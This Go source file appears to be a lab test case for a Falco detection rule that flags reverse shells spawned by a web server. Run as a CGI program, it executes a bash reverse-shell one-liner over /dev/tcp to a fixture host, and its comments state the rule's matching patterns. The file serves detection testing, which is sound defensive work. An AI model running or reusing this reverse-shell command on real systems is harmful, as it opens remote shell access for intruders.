// TTP composite: web_reverse_shell
//
// Rule under test
//   Name:     Reverse Shell from Web Server
//   Ruleset:  Falco rules, commit e822409d (falco-sandbox_rules.yaml)
//   Fires on: A web-server process spawns a process whose command line matches
//             a reverse-shell pattern (such as containing "/dev/tcp/" or "bash
//             -i").
//
// Behavior
//   1. Execute /bin/bash -c "bash -i >& /dev/tcp/198.18.0.1/4446 0>&1".
//   2. Read /tmp/lab/received and confirm it holds SHELL_OK.
//
// Remarks
//   The program runs as an Apache CGI executable, so its parent is the web
//   server; relies on a harness fixture service at 198.18.0.1:4446 that
//   records the received bytes to /tmp/lab/received.

package main

import (
	"fmt"
	"github.com/michaellong/telemetry-lab/ttp-composite/linux/go/internal/fixture"
	"os"
	"os/exec"
)

func main() {
	if !fixture.Begin("web_reverse_shell") {
		return
	}
	cmd := exec.Command("/bin/bash", "-c", "bash -i >& /dev/tcp/198.18.0.1/4446 0>&1")
	data, err := cmd.Output()
	fixture.Must(err)
	fixture.Check(string(data) == "", "utility output")
	got, err := os.ReadFile("/tmp/lab/received")
	fixture.Must(err)
	fixture.Check(string(got) == "SHELL_OK", "fixture bytes")
	fmt.Print("CASE_OK web_reverse_shell\n")
}
